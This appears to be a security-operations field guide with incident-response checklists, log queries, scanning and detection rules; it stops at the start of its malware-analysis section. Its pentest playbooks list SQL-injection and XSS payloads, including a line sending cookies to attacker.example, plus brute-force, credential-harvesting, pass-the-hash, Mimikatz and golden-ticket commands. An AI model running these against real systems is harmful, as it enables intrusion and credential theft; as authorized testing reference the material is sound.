# 🛡️ Cybersecurity Operational Playbooks

<a id="practical-field-guide-for-daily-security-operations"></a>

**Practical Field Guide for Daily Security Operations**

**⚡ Jump to:** [Quick Reference Cards](#-quick-reference-cards) · [Checklist Templates](#️-checklist-templates)

## 🎯 Purpose

A day-to-day operational reference spanning six core security functions - incident response, vulnerability assessment, penetration testing, network security, malware analysis, and threat hunting - built around specific, named scenarios (e.g., "Suspected Account Compromise") rather than abstract methodology.

## ⚙️ Function

Each of the six sections contains multiple standalone playbooks, each triggered by a specific indicator (e.g., a SIEM alert type) and structured as: trigger indicators → immediate actions → investigation steps → containment/remediation → closure criteria. Unlike `NetworkAuditPlayBook.md` (one long engagement procedure) or the Purple Team files (attack/detect exercises), this file is a **library of discrete, independently-triggerable playbooks** - pull out exactly the one matching your current alert.

## 🏆 Goal

Give a security operations team a single field guide covering the most common day-to-day scenarios across all six domains, so an analyst doesn't need to hunt across six different documents mid-incident.

## 📋 When To Use

- A specific alert or trigger fires and you need the matching playbook fast (check the Table of Contents for the closest match)
- Building or standardizing SOC runbooks across a team
- Cross-training analysts on domains outside their usual specialty (e.g., a network analyst covering malware triage)

<a id="table-of-contents"></a>
## 📑 Table Of Contents

- [Incident Response Playbooks](#-incident-response-playbooks)
- [Vulnerability Assessment Playbooks](#-vulnerability-assessment-playbooks)
- [Penetration Testing Playbooks](#-penetration-testing-playbooks)
- [Network Security Playbooks](#️-network-security-playbooks)
- [Malware Analysis Playbooks](#-malware-analysis-playbooks)
- [Threat Hunting Playbooks](#-threat-hunting-playbooks)
- [Quick Reference Cards](#-quick-reference-cards)
- [Automation Scripts](#-automation-scripts)
- [Checklist Templates](#️-checklist-templates)
- [Emergency Response Contacts](#-emergency-response-contacts)
- [See Also](#-see-also)

<a id="incident-response-playbooks"></a>
## 🚨 Incident Response Playbooks

![Operational incident playbooks require evidence-based triage, approved and proportionate containment and verification before declaring recovery](../assets/diagrams/incident-casebook-scope-evidence-action-approval.svg)

*Conceptual incident workflow.* The time windows below are **illustrative exercise targets**, not mandated SLAs, validated containment durations or regulatory notification deadlines. Decision makers must apply incident severity, preservation requirements, safety, operational impact and applicable law. See [NIST SP 800-61 Rev. 3](https://csrc.nist.gov/pubs/sp/800/61/r3/final) and the [enhanced incident response playbook](BlueTeam_IncResp_Enhanced.md). Checklist boxes inside fenced blocks are **not shell commands** and should not be pasted into a terminal.

### Playbook 1: Suspected Account Compromise

#### Trigger Indicators
- Unusual login locations/times
- Password reset requests
- Suspicious email activity
- Multi-factor authentication alerts
- Reports of unauthorized access

#### Response Steps

##### Phase 1: Immediate Actions (0-15 Minutes)
```text
□ Confirm incident with affected user
□ Document initial report (who, what, when, where)
□ Notify security team and management
□ Preserve logs (email, authentication, VPN)
□ Take initial screenshots
```

##### Phase 2: Containment (15-60 Minutes)
```text
□ Disable/suspend compromised account
□ Reset password for affected account
□ Terminate all active sessions
□ Review and revoke API tokens/keys
□ Enable enhanced monitoring on account
□ Check for forwarding rules (email)
□ Review recent account activity
□ Identify lateral movement attempts
```

##### Phase 3: Investigation (1-4 Hours)
```text
# Email investigation
□ Check email rules and filters
□ Review sent items and deleted items
□ Check email forwards and delegates
□ Review calendar access and shares

# Authentication logs
□ Review successful logins (IPs, times, devices)
□ Check failed authentication attempts
□ Review MFA enrollment changes
□ Check password reset history

# Activity review
□ File access/downloads
□ Configuration changes
□ Data exfiltration indicators
□ Lateral movement attempts
```

##### Phase 4: Eradication (2-8 Hours)
```text
□ Remove malicious email rules
□ Remove unauthorized delegates
□ Delete suspicious emails
□ Remove unauthorized devices
□ Reset all compromised credentials
□ Clear cached credentials
□ Force sign-out all devices
```

##### Phase 5: Recovery (4-24 Hours)
```text
□ Restore account with new credentials
□ Re-enable MFA with new device
□ Restore legitimate email rules
□ Verify account settings
□ Restore delegates (if legitimate)
□ Monitor account for 72 hours
□ User re-authentication training
```

##### Phase 6: Post-Incident (1-7 Days)
```text
□ Complete incident report
□ Timeline documentation
□ Lessons learned session
□ Update security policies
□ User security awareness training
□ Implement additional controls
□ Close incident ticket
```

#### Investigation Queries

##### Microsoft 365 / Microsoft Entra ID
```powershell
# Recent sign-ins
Get-MgAuditLogSignIn -Filter "userPrincipalName eq 'user@example.test'" | Select-Object CreatedDateTime, UserPrincipalName, IPAddress, Location, Status

# Recent activities
Search-UnifiedAuditLog -StartDate (Get-Date).AddDays(-7) -EndDate (Get-Date) -UserIds user@example.test -ResultSize 5000   # default is only 100 records

# Mailbox rule changes
# -StartDate/-EndDate are mandatory for Search-UnifiedAuditLog
Search-UnifiedAuditLog -StartDate (Get-Date).AddDays(-7) -EndDate (Get-Date) -UserIds user@example.com -Operations New-InboxRule,Set-InboxRule,UpdateInboxRules -ResultSize 5000
# Per Microsoft Purview audit activities: New-/Set-InboxRule = rules created/modified in Outlook on the web;
# UpdateInboxRules = rules created, modified, or removed from the Outlook client
```

##### Linux Systems
```bash
# Authentication logs
grep "user" /var/log/auth.log
grep "Failed password" /var/log/auth.log
last -f /var/log/wtmp
lastb -f /var/log/btmp

# User activity
sed -n '1,200p' /home/user/.bash_history  # Read a working copy; don't import history into analyst shell
find /home/user -type f -mtime -7
```

##### Windows Systems
```powershell
# Event log analysis
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4624,4625} -MaxEvents 500 | Where-Object { $_.Message -like '*username*' }

# Login history
Get-WinEvent -FilterHashtable @{LogName='Security';ID=4624}

# PowerShell history
Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
```

---

### Playbook 2: Ransomware Incident

> [!IMPORTANT]
> **On a live incident, work from the [Ransomware Response Playbook](ransomware-response-playbook.md).** It covers insurer, counsel and evidence decisions in more detail. This section is the shorter checklist. In both, protect backups and call the insurer's breach hotline **first**, and rebuild affected computers rather than cleaning them.

#### Trigger Indicators
- Multiple files encrypted with unusual extensions
- Ransom notes appearing on systems
- Inability to access files
- Suspicious scheduled tasks
- Network share encryption
- Performance degradation

#### Response Steps

##### Phase 1: Immediate Actions (0-5 Minutes) ⚠️ Critical
```text
□ Avoid unplanned reboots; incident lead decides based on safety, encryption/key state and volatile-evidence needs
□ Isolate infected systems from network (pull cable)
□ Disconnect or lock backups NOW, before anything else can reach them
□ Call the cyber-insurance breach hotline before hiring help or changing systems
□ Alert security team and management IMMEDIATELY
□ Activate incident response team
□ Document everything with timestamps
```

##### Phase 2: Containment (5-30 Minutes)
```text
□ Identify patient zero
□ Isolate all affected systems
□ Disable wireless connections
□ Disconnect VPN connections
□ Identify ransomware variant (ransom note, file extensions)
□ Check backup integrity
□ Disable user accounts on infected systems
□ Block C2 domains/IPs at firewall
□ Confirm backups are still disconnected from the network (first done in Phase 1)
```

##### Phase 3: Assessment (30 Minutes - 2 Hours)
```text
# Identify scope
□ Number of affected systems
□ Types of files encrypted
□ Network shares affected
□ Database servers impacted
□ Backup system status
□ Cloud storage impact

# Collect evidence
□ Ransom note (screenshot, copy text)
□ Sample encrypted files
□ Running processes
□ Network connections
□ Scheduled tasks
□ Registry autorun keys
□ Event logs
```

##### Phase 4: Identification

**The following is an analyst checklist, not executable Bash.** Do not upload case materials automatically. Review disclosure, privacy and contractual restrictions before sharing any samples.

```text
# Identify ransomware variant
1. First classify and locally analyze the ransom note; consult a reputable identification service only when explicitly approved
2. Do not upload encrypted files, notes or client evidence to any third party without legal/privacy review and explicit authorization
3. Check extension against known ransomware
4. Search for decryption tools

# File analysis
file encrypted_file
strings encrypted_file | head -50
exiftool encrypted_file
```

##### Phase 5: Eradication

**Procedure checklist, not executable Bash:** Remediation choices should be evidence-led and authorized; do not destroy potential forensic evidence by default.

```text
# Do not make payment decisions from this checklist. Involve incident leadership, legal counsel, insurer and applicable sanctions guidance.

# Preserve evidence (memory and disk images) first, then wipe and rebuild from known-clean media.
# The cleaning steps below help you find what the attacker left. They do not make a computer safe to return to use.

# Find and record the infection
□ Boot into safe mode or live USB
□ Run antimalware scans
□ Remove scheduled tasks
□ Remove registry persistence
□ Remove suspicious files
□ Check for secondary infections
□ Verify removal with multiple tools
```

```bat
:: Windows system-file repair: not a ransomware removal step, and it changes the disk.
:: Use it only on a computer you have already imaged or ruled out as affected.
:: Safe mode boot
:: Run in Command Prompt (Admin)
DISM /Online /Cleanup-Image /RestoreHealth
sfc /scannow

:: List persistence (read-only; record what you find)
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
schtasks /query /fo LIST /v
```

##### Phase 6: Recovery
```text
# Restore from backups
□ Verify backup integrity
□ Test restore on isolated system
□ Rebuild from known-clean media, then restore critical systems first
□ Validate restored data
□ Check for persistence mechanisms
□ Apply security patches
□ Change all passwords
```

NIST CSF 2.0 RC.RP-03 asks that "the integrity of backups and other restoration assets is verified before using them for restoration", and RC.RP-05 that "the integrity of restored assets is verified, systems and services are restored, and normal operating status is confirmed" ([NIST CSWP 29](https://nvlpubs.nist.gov/nistpubs/CSWP/NIST.CSWP.29.pdf)). Restore the snapshot taken **before** the event, not simply the latest one, and check the restored files against known hashes.

**Canonical reference:** [Backup & Restore Recovery Lab](../IncidentResponse/Recovery/labs/backup-restore/README.md) — this section is a summary; the lab records the restore checks (append-only repository, pre-event restore verified by SHA-256, `restic check --read-data`) with observed CI evidence.

> [!WARNING]
> Run PhotoRec or TestDisk only against a forensic **copy** of the affected disk, after the evidence-preservation decision, and write recovered files to separate media. Running carving tools on the original evidence disk can alter it.

```bash
# Check for free decryptors
# Visit No More Ransom Project
# https://www.nomoreransom.org/

# File recovery attempts (if no backup), on the forensic copy and never on /dev/sda
photorec /cases/CASE-ID/disk-copy.dd
testdisk /cases/CASE-ID/disk-copy.dd
```

##### Phase 7: Post-Incident
```text
□ Complete forensic analysis
□ Root cause analysis
□ Update security controls
□ Patch vulnerabilities
□ Implement EDR/XDR
□ User security training
□ Backup validation process
□ Incident report to management
□ Law enforcement notification (if required)
□ Insurance follow-up (first notice belongs in Phase 1)
```

#### Prevention Checklist
```text
□ Regular offline backups (3-2-1 rule)
□ Endpoint protection with behavior analysis
□ Email security and filtering
□ User security awareness training
□ Patch management process
□ Network segmentation
□ Principle of least privilege
□ MFA on all critical systems
□ Application whitelisting
□ Regular security audits
```

The CISA 3-2-1 rule is "3 copies of important files", "2 different types of storage media" and "1 copy stored off-site" ([CISA](https://www.cisa.gov/back-government-data)). The 3-2-1-1-0 variant (one offline or immutable copy, zero restore errors) is an industry convention from backup vendors, not a NIST or CISA standard.

---

### Playbook 3: Data Breach Response

#### Trigger Indicators
- Unusual data transfers
- Database dumps detected
- Credentials found on dark web
- External notification of breach
- Suspicious database queries
- Data appearing on breach sites

#### Response Steps

##### Phase 1: Detection & Initial Assessment (0-1 Hour)
```text
□ Confirm breach indicators
□ Identify data classification level
□ Estimate scope (number of records)
□ Identify affected systems
□ Activate incident response team
□ Preserve evidence
□ Begin timeline documentation
```

##### Phase 2: Containment (1-4 Hours)
```text
□ Isolate affected systems
□ Block unauthorized access
□ Reset compromised credentials
□ Patch vulnerabilities
□ Review access logs
□ Implement enhanced monitoring
□ Secure backup systems
```

##### Phase 3: Investigation (4-48 Hours)
```text
# Data analysis
□ What data was accessed?
□ How was data exfiltrated?
□ When did breach occur?
□ Who is responsible (threat actor)?
□ What vulnerability was exploited?

# Log analysis
□ Database access logs
□ File access logs
□ Network traffic logs
□ Authentication logs
□ Application logs
□ Firewall logs
```

```bash
# Database investigation
# MySQL
SELECT * FROM mysql.general_log WHERE event_time > 'YYYY-MM-DD';
SHOW PROCESSLIST;

# PostgreSQL
SELECT * FROM pg_stat_activity;

# Check for data exfiltration
grep -i "SELECT.*FROM" /var/log/mysql/mysql.log
grep -i "DUMP" /var/log/mysql/mysql.log
```

##### Phase 4: Eradication (24-72 Hours)
```text
□ Remove attacker access
□ Patch all vulnerabilities
□ Update security configurations
□ Remove malware/backdoors
□ Harden systems
□ Implement security controls
```

##### Phase 5: Recovery (3-7 Days)
```text
□ Restore systems from clean backups
□ Verify data integrity
□ Implement additional security
□ Reset all credentials
□ Re-enable systems gradually
□ Monitor for re-compromise
```

##### Phase 6: Notification & Compliance (Case-Specific Legal Deadline)

**Important distinction:** Under [GDPR Article 33](https://eur-lex.europa.eu/eli/reg/2016/679/oj), controllers generally notify a competent supervisory authority without undue delay and, where feasible, within 72 hours **after becoming aware of a reportable personal-data breach**; exceptions and reasons for delays apply. [Article 34](https://eur-lex.europa.eu/eli/reg/2016/679/oj) separately requires communication to affected individuals **without undue delay** where the specified high-risk threshold is met, subject to exceptions. Not every security incident is a reportable personal-data breach. Do not interpret this checklist as legal advice or a fixed deadline for all recipients.
```text
⚠️ Legal/Regulatory Requirements

□ Internal notification
  - Executive management
  - Legal counsel
  - PR/Communications
  - Compliance officer

□ External notification (if required)
  - Affected individuals: GDPR Art. 34 requires notice without undue delay where the breach is likely to result in a high risk, subject to its exceptions
  - Regulatory bodies
  - Law enforcement
  - Credit bureaus
  - Insurance provider
  - Business partners

□ Documentation
  - What data was breached
  - How many records affected
  - What mitigation steps taken
  - Contact information for questions
```

##### Phase 7: Post-Incident (1-30 Days)
```text
□ Forensic analysis report
□ Root cause analysis
□ Lessons learned session
□ Security improvement plan
□ Policy updates
□ User training
□ Penetration testing
□ Compliance audit
□ Final incident report
```

#### Breach Investigation Queries

```sql
-- Suspicious database activity
SELECT * FROM information_schema.processlist
WHERE command != 'Sleep' AND user != 'system_user';

-- Large data extractions
SELECT * FROM mysql.slow_log
WHERE query_time > 10
ORDER BY start_time DESC;

-- Failed authentication attempts
SELECT username, COUNT(*) AS failures FROM failed_logins
WHERE timestamp > DATE_SUB(NOW(), INTERVAL 24 HOUR)
GROUP BY username
HAVING COUNT(*) > 10;
```

<a id="vulnerability-assessment-playbooks"></a>
## 🎯 Vulnerability Assessment Playbooks

### Playbook 4: Internal Network Assessment

#### Objective
Identify vulnerabilities in internal network infrastructure

#### Scope Definition

Before scanning, confirm the approved CIDR, excluded hosts, ports, rate, timeframe, monitoring contacts, and stop conditions. The block below uses the documentation-only TEST-NET range `192.0.2.0/24`; replace it only with a range explicitly assigned to this assessment.

#### Phase 1: Network Discovery (1-2 Hours)
```bash
# Documentation-only placeholder; set to a validated, approved CIDR before use.
TARGET_CIDR="192.0.2.0/24"

# Discover hosts in the authorized range.
nmap -sn "$TARGET_CIDR" -oA discovery_scan

# Start with a limited common-port sample and conservative timing.
nmap -sS -T2 --top-ports 100 "$TARGET_CIDR" -oA limited_port_scan

# Run service detection only against discovered, in-scope hosts.
# Expand ports or timing only when the owner has explicitly approved it.
nmap -sV -T2 -p 22,80,443,445 target_host -oA service_scan

# Use a detailed scan only for a specifically approved target and port range.
```

#### Phase 2: Service Enumeration (2-4 Hours)
```bash
# SMB enumeration
enum4linux -a target_host
smbclient -L //target_host
smbmap -H target_host
nxc smb target_host -u '' -p ''   # NetExec (nxc) replaces the archived CrackMapExec

# HTTP/HTTPS enumeration
nikto -h http://target_host
whatweb target_host
curl -I http://target_host

# FTP enumeration
nmap -p 21 --script ftp-* target_host

# SNMP enumeration
snmpwalk -v 2c -c public target_host
onesixtyone -c community.txt target_host

# DNS enumeration
dig @dns_server domain.com ANY
dig @dns_server domain.com AXFR
dnsrecon -d domain.com
```

#### Phase 3: Vulnerability Scanning (2-6 Hours)
```bash
# Nmap NSE vulnerability scan
nmap --script vuln target_host -oA vuln_scan

# OpenVAS scan
# Launch from web interface

# Nessus scan
# Launch from web interface

# Manual checks
testssl.sh https://target_host
sslscan target_host
```

#### Phase 4: Manual Testing (4-8 Hours)
```bash
# Web application testing
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt
ffuf -u http://target/FUZZ -w wordlist.txt

# Check for default credentials
# -C expects colon-separated login:pass lines; SecLists default-passwords.csv is comma-separated vendor data
hydra -C /usr/share/seclists/Passwords/Default-Credentials/ssh-betterdefaultpasslist.txt target ssh

# SQL injection testing
sqlmap -u "http://target/page?id=1" --dbs

# File upload testing
# Test upload restrictions
# Try various file types
# Check for path traversal
```

#### Phase 5: Analysis & Prioritization (2-4 Hours)
```text
Risk Matrix:
┌─────────────┬──────────┬──────────┬──────────┐
│             │   Low    │  Medium  │   High   │
├─────────────┼──────────┼──────────┼──────────┤
│ Critical    │ Medium   │   High   │ Critical │
├─────────────┼──────────┼──────────┼──────────┤
│ High        │  Low     │  Medium  │   High   │
├─────────────┼──────────┼──────────┼──────────┤
│ Medium      │  Low     │   Low    │  Medium  │
├─────────────┼──────────┼──────────┼──────────┤
│ Low         │  Info    │   Low    │   Low    │
└─────────────┴──────────┴──────────┴──────────┘
               Likelihood
```

```text
Prioritization criteria:
□ CVSS score
□ Exploit availability
□ Asset criticality
□ Data sensitivity
□ Exposure level
□ Business impact
```

#### Phase 6: Reporting (4-8 Hours)
```text
Report Structure:
□ Executive Summary
  - Overview of findings
  - Risk summary
  - Key recommendations
  
□ Methodology
  - Tools used
  - Testing approach
  - Limitations
  
□ Findings
  - Vulnerability description
  - Affected systems
  - Risk rating
  - Proof of concept
  - Remediation steps
  - References (CVE, etc.)
  
□ Recommendations
  - Prioritized action plan
  - Quick wins
  - Long-term improvements
  
□ Appendices
  - Detailed scan results
  - Tool outputs
  - Screenshots
```

#### Common Vulnerability Checks

##### Critical Findings
```bash
# Check for MS17-010 (EternalBlue)
nmap -p 445 --script smb-vuln-ms17-010 target

# Check for BlueKeep (CVE-2019-0708)
# NOTE: rdp-vuln-ms19-0708 is NOT bundled with Nmap (absent from the Nmap 7.991 script set);
# it is a third-party NSE script that must be obtained and reviewed separately.
nmap -p 3389 --script rdp-vuln-ms19-0708 target

# Check for Log4Shell (CVE-2021-44228)
# NOTE: Nmap does not ship a Log4Shell script; any http-vuln-cve2021-44228/log4shell NSE
# script is third-party, and reliable detection usually needs an out-of-band callback service.
nmap -p 8080 --script http-vuln-cve2021-44228 target

# Check for Shellshock
nmap -p 80 --script http-shellshock --script-args uri=/cgi-bin/test.sh target
```

##### High Findings
```bash
# Default credentials
hydra -C default-creds.txt target protocol

# Weak SSL/TLS
testssl.sh --severity HIGH target

# Anonymous FTP
ftp target
# Try: anonymous / anonymous

# Open SMB shares
smbclient -L //target -N
```

---

### Playbook 5: External Perimeter Assessment

#### Objective
Assess external-facing systems and identify attack surface

#### Phase 1: Asset Discovery (1-3 Hours)
```bash
# Subdomain enumeration
subfinder -d domain.com -o subdomains.txt
amass enum -d domain.com
assetfinder --subs-only domain.com

# DNS reconnaissance
dig domain.com ANY   # many resolvers return minimal ANY answers (RFC 8482); query types individually
dig domain.com MX
dig domain.com NS
host -t ns domain.com

# Reverse DNS
for ip in $(cat ip_list.txt); do host $ip; done

# SSL certificate transparency
curl -s "https://crt.sh/?q=%25.domain.com&output=json" | jq -r '.[].name_value' | sort -u

# Shodan
shodan search "org:\"Company Name\""
```

#### Phase 2: Port Scanning (2-4 Hours)
```bash
# Quick scan of common ports
nmap -sS -T4 -Pn -p 80,443,22,21,25,3389,8080,8443 target -oA quick

# Full port scan
nmap -sS -T4 -Pn -p- target -oA fullscan

# Service detection
nmap -sV -sC -p $(cat ports.txt) target -oA detailed
```

#### Phase 3: Web Application Assessment (4-8 Hours)
Use the [web assessment guide](../WebAppSecurity/methodology.md) to document permitted endpoints, technology evidence and known uncertainties before validation.

#### Phase 4: Email Security Assessment (1-2 Hours)
```bash
# SPF record check
dig example.test TXT | grep spf

# DMARC record check
dig _dmarc.example.test TXT

# DKIM record check
dig default._domainkey.example.test TXT

# MX record check
dig example.test MX
```

#### Phase 5: Cloud Asset Discovery (2-4 Hours)
```bash
# AWS S3 buckets
aws s3 ls s3://company-name --no-sign-request
# Try common naming: company, company-name, company-backup, etc.

# Azure storage
# Try: https://companyname.blob.core.windows.net/
# Try: https://company-name.blob.core.windows.net/

# Google Cloud Storage
# Try: https://storage.googleapis.com/company-name
# Try: https://storage.googleapis.com/companyname

# Check for exposed credentials
grep -r "api_key\|apikey\|api-key" source_code/
grep -r "secret\|password\|token" source_code/
```

#### Phase 6: Information Leakage Check (2-3 Hours)
```bash
# Google dorking
site:example.test filetype:pdf
site:example.test inurl:admin
site:example.test intitle:"index of"
site:example.test ext:sql | ext:txt | ext:log

# GitHub reconnaissance
# Search for: "example.com" password
# Search for: "example.com" api_key
# Search for: "example.com" secret

# Pastebin/paste sites
# Search for company domain
# Search for employee emails
```

#### Deliverables Checklist
```text
□ Asset inventory (IPs, domains, subdomains)
□ Open ports and services
□ Web application findings
□ Email security posture
□ Cloud exposure
□ Information leakage
□ Prioritized risk assessment
□ Remediation recommendations
```

<a id="penetration-testing-playbooks"></a>
## 🧪 Penetration Testing Playbooks

### Playbook 6: Web Application Penetration Test

#### Phase 1: Information Gathering
```bash
# Application mapping
□ Identify entry points
□ Map application flow
□ Identify user roles
□ Document functionality
□ Identify technologies used

# Tools
whatweb -a 3 https://example.test
# Wappalyzer requires a separately installed supported client or browser extension.
# BuiltWith is a web service: https://builtwith.com/example.test
```

#### Phase 2: Authentication Testing
```bash
# Test for:
□ Weak password policy
□ Username enumeration
□ Account lockout mechanism
□ Session management
□ Remember me functionality
□ Password reset flow
□ Multi-factor authentication bypass

# Brute force (authorized testing only)
hydra -l admin -P passwords.txt example.test https-post-form "/login:username=^USER^&password=^PASS^:F=incorrect"

# Session testing
# Check cookie flags: Secure, HttpOnly, SameSite
# Test session timeout
# Test session fixation
# Test for concurrent sessions
```

**Canonical reference:** [Session & token lifecycle](../WebAppSecurity/session-and-token-lifecycle.md) covers cookie attributes, rotation, timeouts and logout.

#### Phase 3: Authorization Testing
Use synthetic identities and known test objects. Record the expected access decision, observed response and whether application state changed. Follow the [authorization test plan](../WebAppSecurity/methodology.md).

#### Phase 4: Input Validation Testing

##### SQL Injection
```sql
# Authentication bypass
' OR '1'='1'--
admin'--
' OR '1'='1'/*

# Error-based
' AND 1=CONVERT(int,(SELECT @@version))--

# Union-based
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT username,password,email FROM users--

# Boolean-based blind
' AND 1=1--
' AND 1=2--

# Time-based blind
'; WAITFOR DELAY '00:00:05'--
' OR SLEEP(5)--
```

##### XSS Testing
```html
# Reflected XSS
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>

# Stored XSS
<script>document.location='http://attacker.example/?c='+document.cookie</script>

# DOM XSS
# Check JavaScript that processes URL parameters
# Test with: #<script>alert('XSS')</script>
```

##### Command Injection
Review how input reaches an interpreter, verify parameterization or fixed argument construction and confirm that rejected inputs leave application state unchanged. See the [OWASP control guide](../WebAppSecurity/owasp-top-10.md).

##### File Upload Vulnerabilities
```text
Test cases:
□ PHP web shell (shell.php)
□ Double extension (shell.php.jpg)
□ Null byte (shell.php%00.jpg)
□ MIME type manipulation
□ Path traversal (../../shell.php)
□ Large file DoS
□ Malicious file content
```

#### Phase 5: Business Logic Testing
```text
Test for:
□ Payment bypass
□ Coupon code abuse
□ Race conditions
□ Workflow bypass
□ Cart manipulation
□ Price manipulation
□ Negative values
□ Quantity manipulation
```

#### Phase 6: Client-Side Testing
```javascript
# Local storage inspection
localStorage
sessionStorage

# Cookie inspection
document.cookie

# JavaScript analysis
# Check for:
- Sensitive data in JS
- API keys
- Internal URLs
- Debug code
```

#### Test Report Template

The fields in this fenced example are **intentional fill-in values**, not completed findings. Replace each bracketed field with evidence from an authorized assessment. If no CVE or CWE applies, write **Not applicable / not established** rather than inventing an identifier. Never publish real client URLs, credentials, or screenshots in this repository. Validate severity against the relevant CVSS version and the environment's actual impact.

```markdown
# Vulnerability Title

**Severity:** Critical/High/Medium/Low
**CVSS Score:** X.X
**CWE:** CWE-XXX

## Description
[Detailed description of vulnerability]

## Affected Components
- URL: https://example.test/vulnerable-page
- Parameter: vulnerable_param
- HTTP Method: POST

## Proof of Concept
1. Navigate to: https://example.test/vulnerable-page
2. Enter payload: [payload]
3. Observe: [result]

## Impact
[Business and technical impact]

## Remediation
1. [Step 1]
2. [Step 2]
3. [Step 3]

## References
- OWASP: [link]
- CVE: [CVE-XXXX-XXXX]
- CWE: [link]

## Evidence
[Screenshots]
```

---

### Playbook 7: Active Directory Penetration Test

#### Phase 1: Initial Compromise
```bash
# Assuming network access obtained

# Network discovery
nmap -sn 192.168.1.0/24
nxc smb 192.168.1.0/24   # NetExec (nxc); CrackMapExec is archived

# Identify Domain Controller
nmap -p 88,389,636 192.168.1.0/24
```

#### Phase 2: Enumeration
```bash
# Without credentials
enum4linux -a dc_ip
ldapsearch -x -H ldap://dc_ip -b "" -s base namingcontexts   # OpenLDAP 2.6 removed -h/-p; use -H URI

# With credentials
nxc smb dc_ip -u username -p password --users
nxc smb dc_ip -u username -p password --groups
nxc smb dc_ip -u username -p password --shares

# Bloodhound data collection
# bloodhound-python = legacy BloodHound ingestor; for BloodHound CE use bloodhound-ce-python (same core flags)
bloodhound-python -d domain.com -u username -p password -ns dc_ip -c All
```

#### Phase 3: Credential Harvesting
```bash
# LLMNR/NBT-NS poisoning
responder -I eth0 -v   # Responder 3.2.x has no -r/-f options; add -w only if rogue WPAD is in scope

# SMB relay
# First set SMB = Off and HTTP = Off in Responder.conf, or Responder answers on the ports ntlmrelayx needs
impacket-ntlmrelayx -tf targets.txt -smb2support   # ntlmrelayx.py outside Kali packaging

# Kerberoasting
impacket-GetUserSPNs domain.com/username:password -dc-ip dc_ip -request

# AS-REP roasting
impacket-GetNPUsers domain.com/ -usersfile users.txt -dc-ip dc_ip
```

#### Phase 4: Lateral Movement
```bash
# Pass the hash
nxc smb 192.168.1.0/24 -u username -H ntlm_hash --local-auth

# PSExec
impacket-psexec domain/username:password@target_ip

# WMI
impacket-wmiexec domain/username:password@target_ip

# Check local admin access
nxc smb 192.168.1.0/24 -u username -p password --local-auth
```

#### Phase 5: Privilege Escalation
```bash
# Find Domain Admins
net group "Domain Admins" /domain

# Check privileges
whoami /priv
whoami /groups

# Mimikatz (on compromised system)
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
lsadump::secrets
```

#### Phase 6: Domain Dominance
```bash
# DCSync attack
impacket-secretsdump domain/username:password@dc_ip

# Golden ticket
mimikatz # kerberos::golden /user:Administrator /domain:domain.com /sid:S-1-5-21-... /krbtgt:hash /ptt

# Silver ticket
mimikatz # kerberos::golden /user:Administrator /domain:domain.com /sid:S-1-5-21-... /target:service.domain.com /service:cifs /rc4:hash /ptt
```

#### Common AD Attacks Checklist
```text
□ LLMNR/NBT-NS poisoning
□ SMB relay
□ Kerberoasting
□ AS-REP roasting
□ Password spraying
□ GPP password extraction
□ Unconstrained delegation
□ Constrained delegation
□ Pass the hash
□ Pass the ticket
□ Overpass the hash
□ DCSync
□ Golden ticket
□ Silver ticket
□ AdminSDHolder abuse
□ DCShadow
```

<a id="network-security-playbooks"></a>
## 🛡️ Network Security Playbooks

### Playbook 8: Network Intrusion Detection

#### Detection Use Cases

##### Port Scanning Detection
```text
# Snort rule
# Snort 3 removed the rule-level "threshold" option (replaced by event_filter); detection_filter works in Snort 2.9 and Snort 3
# detection_filter requires 20 hits from a source within 60s before the rule is allowed to fire; unlike
# "threshold type threshold" it does not by itself limit later alerts, so add an event_filter to cap volume.
# Snort 3 also ships a dedicated port_scan inspector.
alert tcp any any -> $HOME_NET any (msg:"Possible Port Scan"; flags:S; detection_filter: track by_src, count 20, seconds 60; sid:1000001; rev:2;)

# Investigation
tcpdump -nn -r pcap_file 'tcp[tcpflags] & tcp-syn != 0'
```

##### Brute Force Detection
```bash
# SSH brute force
# Extract the IP by keyword; fixed awk columns shift with 'invalid user' lines and RFC 3339 timestamps
grep "Failed password" /var/log/auth.log | grep -oE 'from [0-9a-fA-F:.]+' | awk '{print $2}' | sort | uniq -c | sort -nr

# RDP brute force (Windows)
# Group by source IpAddress (event 4625 data field index 19) rather than the unique Message text
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625} -MaxEvents 1000 | Group-Object -Property { $_.Properties[19].Value } | Sort-Object Count -Descending | Select-Object -First 20 Count, Name

# Response
# Block source IP
iptables -A INPUT -s attacker_ip -j DROP
ufw deny from attacker_ip
```

##### Data Exfiltration Detection
```text
# Large outbound transfers (per-conversation byte totals; sort by bytes and review non-10.0.0.0/8 peers)
tshark -r pcap_file -q -z conv,ip
netstat -ant | awk '{print $5}' | cut -d: -f1 | sort | uniq -c | sort -nr

# DNS tunneling detection
# Look for:
- High volume of DNS queries
- Long domain names
- Unusual DNS record types (TXT, NULL)
- Queries to random subdomains

# Investigation
tshark -r capture.pcap -Y "dns" -T fields -e dns.qry.name | sort | uniq -c | sort -nr
```

##### Malware C2 Detection
```text
# Indicators
- Beaconing (regular intervals)
- Connections to known bad IPs
- Unusual ports
- Encoded data in HTTP headers

# Beacon detection
# Zeek ships no beaconing script (there is no protocols/http/detect-web-beaconing.zeek);
# generate conn.log, then analyze connection intervals with a tool such as RITA.
zeek -r capture.pcap

# Check connections
netstat -anp | grep ESTABLISHED
ss -tulpn
```

#### Network Monitoring Tools

##### Zeek (Bro)
```bash
# Start Zeek
zeek -i eth0 local

# Analyze PCAP
zeek -r capture.pcap

# Check generated logs
# conn.log - All connections
# http.log - HTTP traffic
# dns.log - DNS queries
# files.log - File transfers
# ssl.log - SSL/TLS connections
```

##### Wireshark Filters
```
# HTTP traffic
http

# Specific IP
ip.addr == 192.168.1.100

# Port
tcp.port == 80

# SYN packets
tcp.flags.syn == 1 && tcp.flags.ack == 0

# Failed connections
tcp.flags.reset == 1

# Large packets
frame.len > 1000

# Suspicious protocols
ftp || telnet || rsh

# File transfers
http.request.method == "POST" || ftp-data
```

<a id="malware-analysis-playbooks"></a>
## 🦠 Malware Analysis Playbooks

### Playbook 9: Malware Triage & Analysis

#### Phase 1: Isolation & Collection
```text
